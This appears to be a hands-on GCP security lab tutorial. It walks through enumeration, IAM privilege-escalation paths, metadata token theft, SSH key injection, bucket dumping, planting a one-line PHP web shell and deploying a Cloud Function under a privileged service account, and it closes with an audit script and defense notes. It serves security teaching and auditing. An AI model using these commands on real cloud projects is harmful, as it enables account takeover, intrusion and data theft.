# GCP Cloud Hacking — Lab

## Overview

Google Cloud Platform has its own unique IAM model, metadata service, and privilege escalation paths. All labs against your **own GCP project** (free tier gives $300 credit for 90 days).

---

## 1. GCP Setup and Enumeration

### Install and authenticate

```bash
# Install gcloud CLI
curl https://sdk.cloud.google.com | bash
exec -l $SHELL
gcloud init

# List accessible projects
gcloud projects list

# Set current project
gcloud config set project PROJECT_ID

# Who am I?
gcloud auth list
gcloud config get-value account
```

### Enable necessary APIs

```bash
gcloud services enable cloudresourcemanager.googleapis.com
gcloud services enable iam.googleapis.com
gcloud services enable compute.googleapis.com
gcloud services enable cloudfunctions.googleapis.com
```

### Resource enumeration

```bash
# Organization structure (if applicable)
gcloud organizations list
gcloud resource-manager folders list --organization ORG_ID

# Compute Engine instances
gcloud compute instances list --format="table(name,zone,status,networkInterfaces[].accessConfigs[].natIP)"

# Cloud Storage buckets
gsutil ls
gsutil ls -L gs://BUCKET_NAME  # Detailed bucket info

# Cloud Functions
gcloud functions list --format="table(name,status,runtime,httpsTrigger.url)"

# Cloud Run services
gcloud run services list --format="table(name,region,url)"

# Cloud SQL databases
gcloud sql instances list --format="table(name,databaseVersion,settings.tier,ipAddresses[].ipAddress)"

# GKE clusters
gcloud container clusters list --format="table(name,zone,status,endpoint)"

# Service accounts
gcloud iam service-accounts list --format="table(email,displayName,disabled)"
```

### List all IAM bindings

```bash
# Full project IAM policy
gcloud projects get-iam-policy PROJECT_ID --format json | jq .

# Filter for specific member
gcloud projects get-iam-policy PROJECT_ID \
  --flatten="bindings[].members[]" \
  --format="table(bindings.role)" \
  --filter="bindings.members:YOUR_EMAIL"

# List service account IAM policies
gcloud iam service-accounts get-iam-policy SA@PROJECT.iam.gserviceaccount.com
```

---

## 2. GCP IAM Privilege Escalation

### Understanding GCP IAM

GCP IAM uses roles that contain permissions. A role like `roles/editor` contains thousands of permissions. "Primitive" roles (Owner, Editor, Viewer) are broad; "Predefined" roles are service-specific; "Custom" roles can be any mix.

```bash
# List all roles in your project
gcloud iam roles list --project PROJECT_ID

# Get a role's permissions
gcloud iam roles describe roles/editor

# List custom roles
gcloud iam roles list --project PROJECT_ID --filter="name:projects/"
```

### Known escalation paths

```bash
# 1. iam.serviceAccounts.actAs — impersonate a more privileged SA
gcloud config set auth/impersonate_service_account SA@PROJECT.iam.gserviceaccount.com
gcloud auth print-access-token
# Now all commands run as that service account

# 2. iam.serviceAccounts.getAccessToken — same as actAs
gcloud auth print-access-token --impersonate-service-account=SA@PROJECT.iam.gserviceaccount.com

# 3. iam.serviceAccountKeys.create — create a new key for a privileged SA
gcloud iam service-accounts keys create sa-key.json \
  --iam-account "SA@PROJECT.iam.gserviceaccount.com"
gcloud auth activate-service-account --key-file=sa-key.json

# 4. iam.roles.update — add permissions to an existing custom role
gcloud iam roles describe custom.role --project PROJECT_ID  # Check current perms
# Add permission that grants you escalation
gcloud iam roles update custom.role \
  --project PROJECT_ID \
  --add-permissions=resourcemanager.projects.setIamPolicy

# 5. resourcemanager.projects.setIamPolicy — grant yourself Owner
gcloud projects add-iam-policy-binding PROJECT_ID \
  --member="user:YOUR_EMAIL" --role="roles/owner"

# 6. iam.serviceAccounts.setIamPolicy on a privileged SA
# Grant actAs permission on this SA to yourself
gcloud iam service-accounts add-iam-policy-binding \
  SA@PROJECT.iam.gserviceaccount.com \
  --member="user:YOUR_EMAIL" \
  --role="roles/iam.serviceAccountTokenCreator"

# 7. deploymentmanager.deployments.create
# Create a deployment that uses a high-privilege service account
```

### Automated escalation scanning

```bash
# GCP-IAM-PrivEsc — checks all escalation paths
git clone https://github.com/RhinoSecurityLabs/GCP-IAM-PrivEsc.git
cd GCP-IAM-PrivEsc
python3 main.py --project-id PROJECT_ID

# GCPwn — GCP exploitation framework
git clone https://github.com/NetSPI/GCPwn.git
python3 gcpwn.py
```

---

## 3. Compute Engine Metadata Attack

GCP metadata service (169.254.169.254) provides service account tokens. Unlike AWS, GCP requires the `Metadata-Flavor: Google` header — this prevents basic SSRF attacks from curl/wget alone.

```bash
# From within a compromised Compute Engine instance:

# Basic metadata (requires Metadata-Flavor header)
curl "http://169.254.169.254/computeMetadata/v1/" \
  -H "Metadata-Flavor: Google"

# Instance details
curl "http://169.254.169.254/computeMetadata/v1/instance/?recursive=true" \
  -H "Metadata-Flavor: Google" | jq .

# Get default service account token
curl "http://169.254.169.254/computeMetadata/v1/instance/service-accounts/default/token" \
  -H "Metadata-Flavor: Google"

# Get token for a specific service account
curl "http://169.254.169.254/computeMetadata/v1/instance/service-accounts/SA@PROJECT.iam.gserviceaccount.com/token" \
  -H "Metadata-Flavor: Google"

# Use the token
TOKEN=$(curl -s "http://169.254.169.254/computeMetadata/v1/instance/service-accounts/default/token" \
  -H "Metadata-Flavor: Google" | jq -r .access_token)

curl -H "Authorization: Bearer $TOKEN" \
  "https://compute.googleapis.com/compute/v1/projects/PROJECT/zones/ZONE/instances"
```

### SSRF on GCP

```bash
# GCP's Metadata-Flavor header requirement blocks naive SSRF
# But if the SSRF allows custom headers (e.g., HTTP library supports it):
curl "http://169.254.169.254/computeMetadata/v1/instance/service-accounts/default/token" \
  -H "Metadata-Flavor: Google"

# Some server-side HTTP libraries might not or might add the header
# Python urllib: NO (blocks)
# Python requests: YES (if attacker controls headers)
# Node.js http: YES (if attacker controls headers)
```

### SSH key injection via metadata

```bash
# If you have compute.instances.setMetadata:
ssh-keygen -t rsa -f gcp_key -N "" -q

# Inject SSH public key into instance metadata (project-wide)
gcloud compute project-info add-metadata \
  --metadata "ssh-keys=attacker:$(cat gcp_key.pub)"

# Or per-instance
gcloud compute instances add-metadata INSTANCE_NAME \
  --metadata "ssh-keys=attacker:$(cat gcp_key.pub)"

# SSH in with the private key
ssh -i gcp_key USERNAME@INSTANCE_IP
```

---

## 4. Cloud Storage Bucket Abuse

```bash
# List all buckets
gsutil ls

# Check IAM policy on a bucket
gsutil iam get gs://BUCKET_NAME

# Check for public access
gsutil iam get gs://BUCKET_NAME | grep -E "allUsers|allAuthenticatedUsers"

# If public: list and download everything
gsutil ls -r gs://BUCKET_NAME
gsutil cp -r gs://BUCKET_NAME ./local-dump/

# Check bucket-level ACLs (legacy)
gsutil acl get gs://BUCKET_NAME

# Check object-level permissions
gsutil ls -L -r gs://BUCKET_NAME | grep -E "gs://|acl|Access"

# Enumeration: try common names
for name in PROJECT-bucket PROJECT-backup PROJECT-logs PROJECT-data; do
    gsutil ls "gs://$name" 2>/dev/null && echo "FOUND: $name"
done

# If writable: upload a web shell (if bucket is public website)
echo '<?php system($_GET["c"]); ?>' > s.php
gsutil cp s.php gs://BUCKET_NAME/

# If bucket has uniform bucket-level access disabled:
# You might be able to set object ACLs
gsutil acl ch -u AllUsers:R gs://BUCKET_NAME/object
```

### Signed URL abuse

```bash
# If you find a signed URL in logs or source code:
# Format: https://storage.googleapis.com/BUCKET/object?GoogleAccessId=...&Expires=...&Signature=...
curl "https://storage.googleapis.com/BUCKET/object?GoogleAccessId=...&Expires=...&Signature=..."

# These often don't expire for days/weeks
```

---

## 5. Cloud Functions / Cloud Run Abuse

```bash
# List all functions
gcloud functions list --format="table(name,runtime,serviceAccountEmail)"

# Get function details (env vars, service account)
gcloud functions describe FUNCTION_NAME --region=REGION \
  --format="json(buildEnvironmentVariables,environmentVariables,serviceAccountEmail)"

# Get function source code
gcloud functions describe FUNCTION_NAME --region=REGION \
  --format="value(sourceArchiveUrl)"  # URL to download source

# If HTTP-triggered: invoke directly
curl https://REGION-PROJECT.cloudfunctions.net/FUNCTION_NAME

# If you can deploy a new version:
# Create a malicious function using the same service account
# The function inherits the SA's permissions
gcloud functions deploy pwned --runtime python39 \
  --trigger-http --entry-point hello \
  --service-account SA@PROJECT.iam.gserviceaccount.com \
  --region REGION

# Cloud Run services
gcloud run services list
gcloud run services describe SERVICE --region=REGION \
  --format="value(spec.template.spec.serviceAccountName)"
```

---

## 6. SQL / BigQuery Enumeration

```bash
# Cloud SQL instances
gcloud sql instances list --format="table(name,databaseVersion,state)"

# Check if a Cloud SQL instance is publicly accessible
gcloud sql instances describe INSTANCE --format="value(settings.ipConfiguration.authorizedNetworks)"

# Connect to Cloud SQL (if authorized)
gcloud sql connect INSTANCE --user=root

# BigQuery datasets (often contain sensitive analytics data)
bq ls  # List datasets in project
bq ls DATASET  # List tables
bq head DATASET.TABLE  # Sample rows
bq query 'SELECT * FROM `PROJECT.DATASET.TABLE` LIMIT 10'

# Check access to BigQuery
gcloud projects get-iam-policy PROJECT_ID \
  --flatten="bindings[].members[]" \
  --filter="bindings.role:bigquery" \
  --format="table(bindings.role,bindings.members)"
```

---

## 7. Lab Script

```bash
#!/bin/bash
# GCP security lab — run against your own project

echo "========================================="
echo "GCP Security Lab"
echo "========================================="

# 1. Authentication
echo -e "\n[1] Active account:"
gcloud auth list --filter=status:ACTIVE --format='value(account)' 2>/dev/null

# 2. Project info
echo -e "\n[2] Current project:"
gcloud config get-value project 2>/dev/null

# 3. IAM bindings (your roles)
echo -e "\n[3] Your IAM roles:"
ACCOUNT=$(gcloud auth list --filter=status:ACTIVE --format='value(account)' 2>/dev/null)
gcloud projects get-iam-policy "$(gcloud config get-value project 2>/dev/null)" \
  --flatten="bindings[].members[]" \
  --format="table(bindings.role)" \
  --filter="bindings.members:$ACCOUNT" 2>/dev/null

# 4. Compute instances
echo -e "\n[4] Compute Engine instances:"
gcloud compute instances list --format="table(name,zone,status)" 2>/dev/null

# 5. Storage buckets
echo -e "\n[5] Storage buckets:"
gsutil ls 2>/dev/null

# 6. Check for public buckets
echo -e "\n[6] Public bucket check:"
for b in $(gsutil ls 2>/dev/null); do
    gsutil iam get "$b" 2>/dev/null | grep -q "allUsers" && echo "  PUBLIC: $b"
done

# 7. Service accounts
echo -e "\n[7] Service accounts:"
gcloud iam service-accounts list --format="table(email)" 2>/dev/null

# 8. SA keys (unmanaged)
echo -e "\n[8] Service account keys:"
for sa in $(gcloud iam service-accounts list --format='value(email)' 2>/dev/null); do
    keys=$(gcloud iam service-accounts keys list --iam-account="$sa" --format='value(KEY_ID)' 2>/dev/null)
    [ -n "$keys" ] && echo "  $sa: has user-managed keys"
done

# 9. Cloud Functions
echo -e "\n[9] Cloud Functions:"
gcloud functions list --format="table(name,status)" 2>/dev/null

# 10. Public Cloud SQL
echo -e "\n[10] Cloud SQL instances with authorized networks:"
gcloud sql instances list --format='value(name)' 2>/dev/null | while read inst; do
    nets=$(gcloud sql instances describe "$inst" --format='value(settings.ipConfiguration.authorizedNetworks)' 2>/dev/null)
    [ "$nets" != "[]" ] && echo "  $inst: $nets"
done

echo -e "\n[+] Lab complete."
```

---

## Tools Summary

| Tool | Purpose |
|---|---|
| `gcloud` / `gsutil` / `bq` | GCP CLI tools |
| `GCP-IAM-PrivEsc` | IAM privilege escalation scanner |
| `GCPwn` | GCP exploitation framework |
| `ScoutSuite` | Multi-cloud security audit (includes GCP) |
| `CloudSploit` | Cloud misconfiguration scanning |

---

## Defense Notes

- **Workload Identity Federation** — no service account keys to manage or leak
- **Uniform bucket-level access** — disable legacy ACLs, use IAM only
- **VPC Service Controls** — prevent data exfiltration from the perimeter
- **Organization policies** — enforce constraints (e.g., `constraints/iam.disableServiceAccountKeyCreation`)
- **Audit Logs** — enable Data Access logs for all services (not just Admin Read)
- **IAM Recommender** — review over-permissioned roles, remove unused bindings
- **OS Login** — use OS Login instead of SSH keys in metadata
- **Shielded VMs** — prevent boot-level persistence
- After this lab: run `gcloud projects get-iam-policy` and review every binding — remove anything with `roles/editor` or `roles/owner` that doesn't need it
